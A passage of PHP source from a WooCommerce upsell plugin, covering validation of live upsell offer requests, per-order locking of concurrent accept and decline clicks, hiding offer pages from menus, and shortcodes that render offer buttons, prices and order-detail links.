			<h2 style="font-weight: 200;"><?php esc_html_e( 'Sorry, Offer expired.', 'upsell-order-bump-offer-for-woocommerce' ); ?></h2><a class="button wc-backward" href="<?php echo esc_url( $shop_page_url ); ?>"><?php esc_html_e( 'Return to Shop ', 'upsell-order-bump-offer-for-woocommerce' ); ?>&rarr;</a>
		</div>
		<?php

		// It just displayes the html itself. Content in it is already escaped.

		wp_die();
	}

	/**
	 * Check that a live upsell request belongs to an upsell actually started for the order.
	 *
	 * @param int    $order_id  Order ID resolved from the order key.
	 * @param string $funnel_id Funnel ID from the request.
	 * @param string $offer_id  Offer ID from the request.
	 * @param string $wp_nonce  Upsell nonce from the request.
	 * @return bool
	 */
	private function is_valid_live_offer_request( $order_id, $funnel_id, $offer_id, $wp_nonce ) {

		if ( empty( $order_id ) || '' === (string) $funnel_id || '' === (string) $offer_id || empty( $wp_nonce ) ) {
			return false;
		}

		if ( ! wp_verify_nonce( $wp_nonce, 'funnel_offers' ) ) {
			return false;
		}

		if ( 'true' !== (string) wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, 'wps_upsell_order_started', true ) ) {
			return false;
		}

		if ( (string) wps_wocfo_hpos_get_meta_data_funnel_builder( $order_id, 'wps_upsell_funnel_id', true ) !== (string) $funnel_id ) {
			return false;
		}

		$all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

		return isset( $all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'][ $offer_id ] );
	}

	/**
	 * Check that a product is one of the products configured for a funnel offer.
	 * Variations of a configured variable product are allowed.
	 *
	 * @param int    $product_id Product ID from the request.
	 * @param string $funnel_id  Funnel ID.
	 * @param string $offer_id   Offer ID.
	 * @return bool
	 */
	private function is_product_in_funnel_offer( $product_id, $funnel_id, $offer_id ) {

		$product_id = absint( $product_id );

		if ( empty( $product_id ) ) {
			return false;
		}

		$all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

		if ( ! isset( $all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'][ $offer_id ] ) ) {
			return false;
		}

		$offer_products = array_filter( array_map( 'absint', (array) $all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'][ $offer_id ] ) );

		if ( in_array( $product_id, $offer_products, true ) ) {
			return true;
		}

		$product = wc_get_product( $product_id );

		return ! empty( $product ) && $product->is_type( 'variation' ) && in_array( absint( $product->get_parent_id() ), $offer_products, true );
	}



	/**
	 * Whether the product of an offer still exists ( not deleted, not in the trash ).
	 *
	 * @param mixed $configured Configured product id(s) of the offer.
	 * @return bool
	 */
	private function is_offer_product_available( $configured ) {
		$configured = (array) $configured;
		$product    = wc_get_product( absint( reset( $configured ) ) );

		return ! empty( $product ) && 'trash' !== $product->get_status();
	}

	/**
	 * Whether an offer quantity can be sold. Units of the same product that are on the order
	 * already are counted too while the order has not reduced the stock yet.
	 *
	 * @param WC_Product $product  Offer product.
	 * @param int|float  $quantity Quantity.
	 * @param WC_Order   $order    Order.
	 * @return bool
	 */
	private function is_offer_quantity_in_stock( $product, $quantity, $order ) {
		if ( $product->managing_stock() && ! $order->get_data_store()->get_stock_reduced( $order ) ) {

			foreach ( $order->get_items() as $item ) {

				$item_product = $item->get_product();

				if ( ! empty( $item_product ) && $item_product->get_stock_managed_by_id() === $product->get_stock_managed_by_id() ) {
					$quantity += $item->get_quantity();
				}
			}
		}

		return $product->is_in_stock() && $product->has_enough_stock( $quantity );
	}

	/**
	 * Claim an order for this request, so that parallel accept / decline requests are handled
	 * one after the other. The claim is released at the end of the request, also after an error.
	 *
	 * @param int  $order_id Order ID.
	 * @param bool $refuse   Show a message when the order stays busy ( otherwise return false ).
	 * @return string|bool 'claimed', 'waited' when another request was handled first, false when not claimed.
	 */
	private function claim_order_for_offer( $order_id, $refuse = true ) {
		global $wpdb;

		if ( empty( $order_id ) ) {
			return false;
		}

		if ( isset( $this->offer_claims[ $order_id ] ) ) {
			return 'claimed';
		}

		$name   = 'wps_upsell_offer_claim_' . absint( $order_id );
		$value  = time() . '-' . wp_generate_password( 12, false );
		$result = 'claimed';

		for ( $try = 0; $try < 80; $try++ ) {

			// The unique option name lets only one request insert the row.
			$claimed = $wpdb->query( $wpdb->prepare( "INSERT IGNORE INTO {$wpdb->options} (option_name, option_value, autoload) VALUES (%s, %s, 'no')", $name, $value ) ); // phpcs:ignore WordPress.DB.DirectDatabaseQuery

			if ( ! $claimed ) {

				// Take over a claim that a crashed request left behind.
				$held = (string) $wpdb->get_var( $wpdb->prepare( "SELECT option_value FROM {$wpdb->options} WHERE option_name = %s", $name ) ); // phpcs:ignore WordPress.DB.DirectDatabaseQuery

				if ( '' !== $held && (int) $held < time() - 5 * MINUTE_IN_SECONDS ) {
					$claimed = $wpdb->query( $wpdb->prepare( "UPDATE {$wpdb->options} SET option_value = %s WHERE option_name = %s AND option_value = %s", $value, $name, $held ) ); // phpcs:ignore WordPress.DB.DirectDatabaseQuery
				}
			}

			if ( $claimed ) {

				$this->offer_claims[ $order_id ] = $value;

				add_action(
					'shutdown',
					static function () use ( $wpdb, $name, $value ) {
						$wpdb->query( $wpdb->prepare( "DELETE FROM {$wpdb->options} WHERE option_name = %s AND option_value = %s", $name, $value ) ); // phpcs:ignore WordPress.DB.DirectDatabaseQuery
					},
					0
				);

				if ( 'waited' === $result ) {

					// The other request changed the order, so read it again.
					clean_post_cache( $order_id );
					if ( class_exists( '\Automattic\WooCommerce\Caches\OrderCache' ) ) {
						wc_get_container()->get( \Automattic\WooCommerce\Caches\OrderCache::class )->remove( $order_id );
					}
				}

				return $result;
			}

			$result = 'waited';
			usleep( 250000 );
		}

		if ( $refuse ) {
			$this->refuse_offer( __( 'Your order is being processed. Please wait a moment and try again.', 'upsell-order-bump-offer-for-woocommerce' ) );
		}

		return false;
	}

	/**
	 * A repeated click that waited for the first one goes to the finished order instead of
	 * the "offer expired" page.
	 *
	 * @param string|bool $claim    Result of claim_order_for_offer().
	 * @param int         $order_id Order ID.
	 * @return void
	 */
	private function maybe_finish_waiting_request( $claim, $order_id ) {
		if ( 'waited' === $claim && $this->expire_further_offers( $order_id ) ) {

			wp_safe_redirect( wc_get_order( $order_id )->get_checkout_order_received_url() );
			exit;
		}
	}

	/**
	 * Do not add the offer, tell the shopper why and lead back to the offer.
	 *
	 * @param string $message Reason.
	 * @return void
	 */
	private function refuse_offer( $message ) {
		$back_url = wp_get_referer();

		if ( empty( $back_url ) ) {
			$back_url = remove_query_arg( array( 'wps_wocuf_pro_buy', 'product_id', 'quantity', 'data' ) );
		}
		?>
		<div style="text-align: center;margin-top: 30px;" id="wps_upsell_offer_refused">
			<h2 style="font-weight: 200;"><?php echo esc_html( $message ); ?></h2>
			<a class="button wc-backward" href="<?php echo esc_url( $back_url ); ?>"><?php esc_html_e( 'Back to the offer', 'upsell-order-bump-offer-for-woocommerce' ); ?></a>
		</div>
		<?php

		wp_die( '', '', array( 'response' => 200 ) );
	}

	/**
	 * Hide upsell offer pages from nav menu front-end.
	 *
	 * @param mixed $args args.
	 * @since    3.0.0
	 */
	public function exclude_pages_from_front_end( $args ) {

		$saved_offer_post_ids = get_option( 'wps_upsell_lite_offer_post_ids', array() );

		if ( ! empty( $saved_offer_post_ids ) && is_array( $saved_offer_post_ids ) && count( $saved_offer_post_ids ) ) {

			$exclude_pages     = $saved_offer_post_ids;
			$exclude_pages_ids = '';

			foreach ( $exclude_pages as $_post_id ) {

				if ( ! empty( $exclude_pages_ids ) ) {

					$exclude_pages_ids .= ', ';
				}

				$exclude_pages_ids .= $_post_id;
			}

			if ( ! empty( $args['exclude'] ) ) {

				$args['exclude'] .= ',';
			} else {

				$args['exclude'] = '';
			}

			$args['exclude'] .= $exclude_pages_ids;
		}

		return $args;
	}


	/**
	 * Hide upsell offer pages from added menu list in customizer and admin panel.
	 *
	 * @param mixed $items items.
	 * @since    3.0.0
	 */
	public function exclude_pages_from_menu_list( $items ) {

		$saved_offer_post_ids = get_option( 'wps_upsell_lite_offer_post_ids', array() );

		if ( ! empty( $saved_offer_post_ids ) && is_array( $saved_offer_post_ids ) && count( $saved_offer_post_ids ) ) {

			$exclude_pages     = $saved_offer_post_ids;
			$exclude_pages_ids = array();

			foreach ( $exclude_pages as $_post_id ) {

				array_push( $exclude_pages_ids, (int) $_post_id );
			}

			if ( ! empty( $exclude_pages_ids ) ) {

				foreach ( $items as $key => $item ) {

					if ( in_array( (int) $item->object_id, $exclude_pages_ids, true ) ) {

						unset( $items[ $key ] );
					}
				}
			}
		}

		return $items;
	}


	/**
	 * Remove all styles from offer pages
	 *
	 * @since    3.0.0
	 */
	public function remove_styles_offer_pages() {
		$saved_offer_post_ids = get_option( 'wps_upsell_lite_offer_post_ids', array() );

		if ( ! empty( $saved_offer_post_ids ) && is_array( $saved_offer_post_ids ) && count( $saved_offer_post_ids ) ) {

			global $post;

			if ( ! empty( $post->ID ) && in_array( (int) $post->ID, $saved_offer_post_ids, true ) ) {

				global $wp_styles;

				// To dequeue all wp-content styles.
				foreach ( $wp_styles->registered as $k => $s ) {

					if ( mb_strpos( $s->src, 'wp-content/' ) ) {

						// Except for upsell and elementor plugins.
						if ( mb_strpos( $s->src, 'elementor' ) || mb_strpos( $s->src, 'upsell-order-bump-offer-for-woocommerce' ) || mb_strpos( $s->src, 'upsell-order-bump-offer-for-woocommerce' ) ) {

							continue;
						}

						wp_deregister_style( $k );
					}
				}

				global $wp_scripts;

				// To dequeue all theme scripts.
				foreach ( $wp_scripts->registered as $k => $s ) {

					if ( mb_strpos( $s->src, 'wp-content/themes/' ) ) {

						wp_deregister_script( $k );
					}
				}

				?>

				<style type="text/css">
					body {
						margin: auto;
					}
				</style>

				<?php
			}
		}
	}



	/**
	 * Shortcodes for Upsell action and Product attributes.
	 * The life of this plugin.
	 *
	 * @since    1.0.0
	 */
	public function upsell_shortcodes() {
		// OLD shortcodes.

		// Creating shortcode for accept link on custom page.
		add_shortcode( 'wps_wocuf_pro_yes', array( $this, 'wps_wocuf_pro_custom_page_action_link_yes' ) );

		// creating shortcode for thanks link on custom page.
		add_shortcode( 'wps_wocuf_pro_no', array( $this, 'wps_wocuf_pro_custom_page_action_link_no' ) );

		// creating shortcode for showing product price on custom page.
		add_shortcode( 'wps_wocuf_pro_offer_price', array( $this, 'wps_wocuf_pro_custom_page_product_offer_price' ) );
		// creating shortcode for showing order details link on custom page.
		add_shortcode( 'wps_wocuf_pro_order_details', array( $this, 'wps_wocuf_pro_custom_page_order_details_link' ) );

		// adding shortcode for default funnel offer page.
		add_shortcode( 'wps_wocuf_pro_funnel_default_offer_page', array( $this, 'wps_wocuf_pro_funnel_offers_shortcode' ) );

		// New shortcodes.

		// Upsell Action.

		add_shortcode( 'wps_upsell_yes', array( $this, 'buy_now_shortcode_content' ) );

		add_shortcode( 'wps_upsell_no', array( $this, 'no_thanks_shortcode_content' ) );

		// Product.
		add_shortcode( 'wps_upsell_title', array( $this, 'product_title_shortcode_content' ) );

		add_shortcode( 'wps_upsell_desc', array( $this, 'product_description_shortcode_content' ) );

		add_shortcode( 'wps_upsell_desc_short', array( $this, 'product_short_description_shortcode_content' ) );

		add_shortcode( 'wps_upsell_image', array( $this, 'product_image_shortcode_content' ) );

		add_shortcode( 'wps_upsell_price', array( $this, 'product_price_shortcode_content' ) );

		add_shortcode( 'wps_upsell_product_shipping_price', array( $this, 'upsell_product_shipping_price_shortcode_content' ) );

		add_shortcode( 'wps_upsell_variations', array( $this, 'variations_selector_shortcode_content' ) );

		// Review.
		add_shortcode( 'wps_upsell_star_review', array( $this, 'product_star_review' ) );

		// Default Gutenberg offer.
		add_shortcode( 'wps_upsell_default_offer_identification', array( $this, 'default_offer_identification' ) );

		/**
		 * Shortcodes since v3.0.0.
		 * Quantity Field and Timer Shortcode.
		 */
		add_shortcode( 'wps_upsell_timer', array( $this, 'timer_shortcode_content' ) );

		add_shortcode( 'wps_upsell_quantity', array( $this, 'quantity_shortcode_content' ) );
	}

	/**
	 * Creating shortcode for yes link on custom page.
	 *
	 * @since 1.0.0
	 * @param mixed $atts attributes of the shortcode.
	 * @param mixed $content content under wrapping mode.
	 */
	public function wps_wocuf_pro_custom_page_action_link_yes( $atts, $content = '' ) {
		$atts = shortcode_atts(
			array(
				'style' => '',
				'class' => '',
			),
			$atts
		);

		return $this->wps_wocuf_pro_custom_page_yes_link_for_all(
			array(
				'style' => $atts['style'],
				'class' => $atts['class'],
			),
			$content
		);
	}
	/**
	 * Internal functioning of yes link shortcode.
	 *
	 * @since 1.0.0
	 * @param mixed $atts attributes of the shortcode.
	 * @param mixed $content content under wrapping mode.
	 */
	public function wps_wocuf_pro_custom_page_yes_link_for_all( $atts, $content = '' ) {
		$result = '';

		if ( empty( $atts[0] ) ) {
			$atts[0] = 'yes';
		}

		if ( empty( $atts['style'] ) ) {
			$atts['style'] = '';
		}

		if ( empty( $atts['class'] ) ) {
			$atts['class'] = '';
		}

		$wps_wocuf_pro_all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

		$wps_wocuf_pro_buy_text = get_option( 'wps_wocuf_pro_buy_text', esc_html__( 'Add to my order', 'upsell-order-bump-offer-for-woocommerce' ) );

		if ( empty( $content ) ) {
			$content = $wps_wocuf_pro_buy_text;
		}

		$offer_id = isset( $_GET['ocuf_ofd'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ofd'] ) ) : '';

		$funnel_id = isset( $_GET['ocuf_fid'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_fid'] ) ) : '';

		$order_key = isset( $_GET['ocuf_ok'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) ) : '';

		$wp_nonce = isset( $_GET['ocuf_ns'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ns'] ) ) : '';

		$order_id = wc_get_order_id_by_order_key( $order_key );

		$wps_wocuf_pro_offered_products = isset( $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'] ) ? $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'] : array();

		$wps_wocuf_pro_offered_discount = isset( $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_offer_discount_price'] ) ? $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_offer_discount_price'] : array();

		$wps_wocuf_pro_single_offered_product = '';

		if ( ! empty( $wps_wocuf_pro_offered_products[ $offer_id ] ) ) {

			// In v2.0.0, it was array so handling to get the first product id.
			if ( is_array( $wps_wocuf_pro_offered_products[ $offer_id ] ) && count( $wps_wocuf_pro_offered_products[ $offer_id ] ) ) {

				foreach ( $wps_wocuf_pro_offered_products[ $offer_id ] as $handling_offer_product_id ) {

					$wps_wocuf_pro_single_offered_product = absint( $handling_offer_product_id );
					break;
				}
			} else {

				$wps_wocuf_pro_single_offered_product = absint( $wps_wocuf_pro_offered_products[ $offer_id ] );
			}
		}

		if ( ! empty( $wps_wocuf_pro_single_offered_product ) ) {

			$wps_wocuf_pro_original_offered_product = wc_get_product( $wps_wocuf_pro_single_offered_product );

			$wps_wocuf_pro_offered_product = $this->wps_wocuf_pro_change_offered_product_price( $wps_wocuf_pro_original_offered_product, $wps_wocuf_pro_offered_discount[ $offer_id ] );

			$product = $wps_wocuf_pro_offered_product;

			$result .= '<form method="post" class="wps_wocuf_pro_custom_offer">
							<input type="hidden" name="ocuf_ns" value="' . esc_attr( $wp_nonce ) . '">
							<input type="hidden" name="ocuf_fid" value="' . esc_attr( $funnel_id ) . '">
							<input type="hidden" name="product_id" class="wps_wocuf_pro_variation_id" value="' . absint( $product->get_id() ) . '">
							<input type="hidden" name="ocuf_ofd" value="' . esc_attr( $offer_id ) . '">
							<input type="hidden" name="ocuf_ok" value="' . esc_attr( $order_key ) . '">
							<input type="hidden" name="wps_wocuf_post_nonce" value="' . esc_attr( wp_create_nonce( 'wps_wocuf_field_post_nonce' ) ) . '">
							<input type="hidden" name="wps_wocuf_after_post_nonce" value="' . esc_attr( wp_create_nonce( 'wps_wocuf_after_field_post_nonce' ) ) . '">
							<button style="' . esc_attr( $atts['style'] ) . '" class="wps_wocuf_pro_custom_buy ' . esc_attr( $atts['class'] ) . '" type="submit" onclick="" name="wps_wocuf_pro_buy">' . esc_attr( $content ) . '</button>
						</form>';
		} else {
			$result .= '<form method="post" class="wps_wocuf_pro_custom_offer">
						<input type="hidden" name="ocuf_ns" value="' . esc_attr( $wp_nonce ) . '">
						<input type="hidden" name="ocuf_fid" value="' . esc_attr( $funnel_id ) . '">
						<input type="hidden" name="product_id" class="wps_wocuf_pro_variation_id" value="">
						<input type="hidden" name="ocuf_ofd" value="' . esc_attr( $offer_id ) . '">
						<input type="hidden" name="ocuf_ok" value="' . esc_attr( $order_key ) . '">
						<input type="hidden" name="wps_wocuf_post_nonce" value="' . esc_attr( wp_create_nonce( 'wps_wocuf_field_post_nonce' ) ) . '">
						<input type="hidden" name="wps_wocuf_after_post_nonce" value="' . esc_attr( wp_create_nonce( 'wps_wocuf_after_field_post_nonce' ) ) . '">
						<button style="' . esc_attr( $atts['style'] ) . '" class="wps_wocuf_pro_custom_buy ' . esc_attr( $atts['class'] ) . '" type="submit" name="wps_wocuf_pro_buy">' . esc_attr( $content ) . '</button>
					</form>';
		}

		return $result;
	}

	/**
	 * Creating shortcode for thanks link on custom page.
	 *
	 * @since 1.0.0
	 * @param mixed $atts attributes of the shortcode.
	 * @param mixed $content content under wrapping mode.
	 */
	public function wps_wocuf_pro_custom_page_action_link_no( $atts, $content = '' ) {
		$atts = shortcode_atts(
			array(
				'style' => '',
				'class' => '',
			),
			$atts
		);

		return $this->wps_wocuf_pro_custom_page_no_link_for_all(
			array(
				'style' => $atts['style'],
				'class' => $atts['class'],
			),
			$content
		);
	}

	/**
	 * Creating shortcode for thanks link on custom page for simple as well variable product
	 *
	 * @since 1.0.0
	 * @param mixed $atts attributes of the shortcode.
	 * @param mixed $content content under wrapping mode.
	 */
	public function wps_wocuf_pro_custom_page_no_link_for_all( $atts, $content = '' ) {
		$result = '';

		if ( empty( $atts['style'] ) ) {
			$atts['style'] = '';
		}

		if ( empty( $atts['class'] ) ) {
			$atts['class'] = '';
		}

		$offer_id = isset( $_GET['ocuf_ofd'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ofd'] ) ) : '';

		$funnel_id = isset( $_GET['ocuf_fid'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_fid'] ) ) : '';

		$order_key = isset( $_GET['ocuf_ok'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) ) : '';

		$wp_nonce = isset( $_GET['ocuf_ns'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ns'] ) ) : '';

		$order_id = wc_get_order_id_by_order_key( $order_key );

		$th = 1;

		$wps_wocuf_pro_no_text = get_option( 'wps_wocuf_pro_no_text', esc_html__( 'No,thanks', 'upsell-order-bump-offer-for-woocommerce' ) );

		if ( empty( $content ) ) {
			$content = $wps_wocuf_pro_no_text;
		}

		if ( ! empty( $offer_id ) && ! empty( $order_key ) && ! empty( $wp_nonce ) ) {
			$result .= '<a style="' . esc_attr( $atts['style'] ) . '" class=
			"wps_wocuf_pro_no wps_wocuf_pro_custom_skip ' . esc_attr( $atts['class'] ) . '" 
			href="?ocuf_ns=' . esc_attr( $wp_nonce ) . '
			&ocuf_th=1&ocuf_ok=' . esc_attr( $order_key ) . '
			&ocuf_ofd=' . esc_attr( $offer_id ) . '
			&ocuf_fid=' . esc_attr( $funnel_id ) . '"
			>' . esc_attr( $content ) . '</a>';
		} else {
			$result .= '<a style="' . esc_attr( $atts['style'] ) . '" 
			class="wps_wocuf_pro_custom_skip ' . esc_attr( $atts['class'] ) . '" 
			href="">' . esc_attr( $content ) . '</a>';
		}

		return $result;
	}


	/**
	 * Creating shortcode for special price on custom page.
	 *
	 * @since 1.0.0
	 * @param mixed $atts attributes of the shortcode.
	 * @param mixed $content content under wrapping mode.
	 */
	public function wps_wocuf_pro_custom_page_product_offer_price( $atts, $content = '' ) {
		$atts = shortcode_atts(
			array(
				'style' => '',
				'class' => '',
			),
			$atts
		);

		return $this->wps_wocuf_pro_custom_page_offer_price_for_all(
			array(
				'style' => $atts['style'],
				'class' => $atts['class'],
			),
			$content
		);
	}
	/**
	 * Internal functioning of price shortcode.
	 *
	 * @since 1.0.0
	 * @param mixed $atts attributes of the shortcode.
	 * @param mixed $content content under wrapping mode.
	 */
	public function wps_wocuf_pro_custom_page_offer_price_for_all( $atts, $content = '' ) {
		$result = '';

		if ( empty( $atts['style'] ) ) {
			$atts['style'] = '';
		}

		if ( empty( $atts['class'] ) ) {
			$atts['class'] = '';
		}

		$offer_id = isset( $_GET['ocuf_ofd'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ofd'] ) ) : '';

		$funnel_id = isset( $_GET['ocuf_fid'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_fid'] ) ) : '';

		$order_key = isset( $_GET['ocuf_ok'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) ) : '';

		$wp_nonce = isset( $_GET['ocuf_ns'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ns'] ) ) : '';

		$order_id = wc_get_order_id_by_order_key( $order_key );

		$wps_wocuf_pro_all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

		$wps_wocuf_pro_before_offer_price_text = get_option( 'wps_wocuf_pro_before_offer_price_text', esc_html__( 'Special Offer Price', 'upsell-order-bump-offer-for-woocommerce' ) );

		$wps_wocuf_pro_offered_products = isset( $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'] ) ? $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'] : array();

		$wps_wocuf_pro_offered_discount = isset( $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_offer_discount_price'] ) ? $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_offer_discount_price'] : array();

		$wps_wocuf_pro_single_offered_product = '';

		if ( ! empty( $wps_wocuf_pro_offered_products[ $offer_id ] ) ) {

			// In v2.0.0, it was array so handling to get the first product id.
			if ( is_array( $wps_wocuf_pro_offered_products[ $offer_id ] ) && count( $wps_wocuf_pro_offered_products[ $offer_id ] ) ) {

				foreach ( $wps_wocuf_pro_offered_products[ $offer_id ] as $handling_offer_product_id ) {

					$wps_wocuf_pro_single_offered_product = absint( $handling_offer_product_id );
					break;
				}
			} else {

				$wps_wocuf_pro_single_offered_product = absint( $wps_wocuf_pro_offered_products[ $offer_id ] );
			}
		}

		if ( ! empty( $wps_wocuf_pro_single_offered_product ) ) {

			$wps_wocuf_pro_original_offered_product = wc_get_product( $wps_wocuf_pro_single_offered_product );

			$wps_wocuf_pro_offered_product = $this->wps_wocuf_pro_change_offered_product_price( $wps_wocuf_pro_original_offered_product, $wps_wocuf_pro_offered_discount[ $offer_id ] );

			$product = $wps_wocuf_pro_offered_product;

			$result .= '<div style="' . esc_attr( $atts['style'] ) . '" 
			class="wps_wocuf_pro_custom_offer_price ' . esc_attr( $atts['class'] ) . '">
			' . esc_attr( $wps_wocuf_pro_before_offer_price_text ) . ' :
				 ' . esc_attr( $product->get_price_html() ) . '</div>';
		} else {
			$result .= '<div style="' . esc_attr( $atts['style'] ) . '" 
			class="wps_wocuf_pro_custom_offer_price ' . esc_attr( $atts['class'] ) . '">
			' . esc_attr( $content ) . '</div>';
		}

		return $result;
	}


	/**
	 * Creating shortcode for showing order details page.
	 *
	 * @since 1.0.0
	 * @param mixed $atts attributes of the shortcode.
	 * @param mixed $content content under wrapping mode.
	 */
	public function wps_wocuf_pro_custom_page_order_details_link( $atts, $content = '' ) {
		$atts = shortcode_atts(
			array(
				'style' => '',
				'class' => '',
			),
			$atts
		);

		return $this->wps_wocuf_pro_custom_page_order_details_link_for_all(
			array(
				'style' => $atts['style'],
				'class' => $atts['class'],
			),
			$content
		);
	}
	/**
	 * Showing order details at thankyou page.
	 *
	 * @since 1.0.0
	 * @param mixed $atts attributes of the shortcode.
	 * @param mixed $content content under wrapping mode.
	 */
	public function wps_wocuf_pro_custom_page_order_details_link_for_all( $atts, $content = '' ) {
		$result = '';

		if ( empty( $atts['style'] ) ) {
			$atts['style'] = '';
		}

		if ( empty( $atts['class'] ) ) {
			$atts['class'] = '';
		}

		if ( empty( $content ) ) {
			$content = esc_html__( 'Show Order Details', 'upsell-order-bump-offer-for-woocommerce' );
			$content = apply_filters( 'wps_wocuf_pro_order_details_link_text', $content );
		}

		$order_key = isset( $_GET['ocuf_ok'] ) ? sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) ) : '';

		$order_id = wc_get_order_id_by_order_key( $order_key );

		$order_received_url = wc_get_endpoint_url( 'order-received', $order_id, wc_get_page_permalink( 'checkout' ) );

		$order_received_url = add_query_arg( 'key', rawurlencode( $order_key ), $order_received_url );

		$result = '<a href="' . esc_url( $order_received_url ) . '"
		class="button' . esc_attr( $atts['class'] ) . '" 
		style="' . esc_attr( $atts['style'] ) . '">
		' . esc_attr( $content ) . '</a>';

		return $result;
	}


	/**
	 * Mwb_wocuf_pro_funnel_offers_shortcode.
	 *
	 * @return $result
	 */
	public function wps_wocuf_pro_funnel_offers_shortcode() {
		$result = '';

		if ( isset( $_GET['ocuf_ok'] ) ) {
			$order_key = sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) );

			$order_id = wc_get_order_id_by_order_key( $order_key );

			if ( isset( $_GET['ocuf_ofd'] ) && isset( $_GET['ocuf_fid'] ) ) {
				$offer_id = sanitize_text_field( wp_unslash( $_GET['ocuf_ofd'] ) );

				$funnel_id = sanitize_text_field( wp_unslash( $_GET['ocuf_fid'] ) );

				if ( isset( $_GET['ocuf_ns'] ) ) {

					$wp_nonce = sanitize_text_field( wp_unslash( $_GET['ocuf_ns'] ) );

					if ( ! wp_verify_nonce( $wp_nonce, 'funnel_offers' ) ) {
						wp_die( esc_html__( 'Nonce Not verified', 'upsell-order-bump-offer-for-woocommerce' ) );
					}

					// Only render for the order's own started funnel and one of its offers.
					if ( ! $this->is_valid_live_offer_request( $order_id, $funnel_id, $offer_id, $wp_nonce ) ) {
						return $result;
					}

					$wps_wocuf_pro_all_funnels = get_option( 'wps_wocuf_funnels_list', array() );

					$wps_wocuf_pro_buy_text = get_option( 'wps_wocuf_pro_buy_text', esc_html__( 'Buy Now', 'upsell-order-bump-offer-for-woocommerce' ) );

					$wps_wocuf_pro_no_text = get_option( 'wps_wocuf_pro_no_text', esc_html__( 'No,thanks', 'upsell-order-bump-offer-for-woocommerce' ) );

					$wps_wocuf_pro_before_offer_price_text = get_option( 'wps_wocuf_pro_before_offer_price_text', esc_html__( 'Special Offer Price', 'upsell-order-bump-offer-for-woocommerce' ) );

					$wps_wocuf_pro_offered_products = isset( $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'] ) ? $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_products_in_offer'] : array();

					$wps_wocuf_pro_offered_discount = isset( $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_offer_discount_price'] ) ? $wps_wocuf_pro_all_funnels[ $funnel_id ]['wps_wocuf_offer_discount_price'] : array();

					$wps_wocuf_pro_buy_button_color = get_option( 'wps_wocuf_pro_buy_button_color', '' );

					$ocuf_th_button_color = get_option( 'wps_wocuf_pro_thanks_button_color', '' );

					$result .= '<div style="display:none;" id="wps_wocuf_pro_offer_loader"><img id="wps-wocuf-loading-offer" src="' . WPS_WOCUF_URL_FUNNEL_BUILDER . 'public/images/ajax-loader.gif"></div><div class="wps_wocuf_pro_offer_container"><div class="woocommerce"><div class="wps_wocuf_pro_special_offers_for_you">';

					$wps_wocuf_pro_offer_banner_text = get_option( 'wps_wocuf_pro_offer_banner_text', esc_html__( 'Special Offer For You Only', 'upsell-order-bump-offer-for-woocommerce' ) );

					$result .= '<div class="wps_wocuf_pro_special_offer_banner">
								<h1>' . trim( $wps_wocuf_pro_offer_banner_text, '"' ) . '</h1></div>';

					$wps_wocuf_pro_single_offered_product = '';

					if ( ! empty( $wps_wocuf_pro_offered_products[ $offer_id ] ) ) {

						// In v2.0.0, it was array so handling to get the first product id.
						if ( is_array( $wps_wocuf_pro_offered_products[ $offer_id ] ) && count( $wps_wocuf_pro_offered_products[ $offer_id ] ) ) {

							foreach ( $wps_wocuf_pro_offered_products[ $offer_id ] as $handling_offer_product_id ) {

								$wps_wocuf_pro_single_offered_product = absint( $handling_offer_product_id );
								break;
							}
						} else {

							$wps_wocuf_pro_single_offered_product = absint( $wps_wocuf_pro_offered_products[ $offer_id ] );
						}
					}

					$wps_wocuf_pro_original_offered_product = wc_get_product( $wps_wocuf_pro_single_offered_product );

					$original_price = $wps_wocuf_pro_original_offered_product->get_price_html();

					$product = $wps_wocuf_pro_original_offered_product;

					if ( ! $wps_wocuf_pro_original_offered_product->is_type( 'variable' ) ) {
						$wps_wocuf_pro_offered_product = $this->wps_wocuf_pro_change_offered_product_price( $wps_wocuf_pro_original_offered_product, $wps_wocuf_pro_offered_discount[ $offer_id ] );

						$product = $wps_wocuf_pro_offered_product;
					}

					$result .= '<div class="wps_wocuf_pro_main_wrapper">';

					$image = wp_get_attachment_image_src( get_post_thumbnail_id( $wps_wocuf_pro_single_offered_product ), 'full' );

					if ( empty( $image[0] ) ) {
						$image[0] = wc_placeholder_img_src();
					}

					$result .= '<div class="wps_wocuf_pro_product_image"><img src="' . $image[0] . '"></div>';

					$result .= '<div class="wps_wocuf_pro_offered_product"><div class="wps_wocuf_pro_product_title"><h2>' . $product->get_title() . '</h2></div>';

					$result .= '<div class="wps_wocuf_pro_offered_product_description">
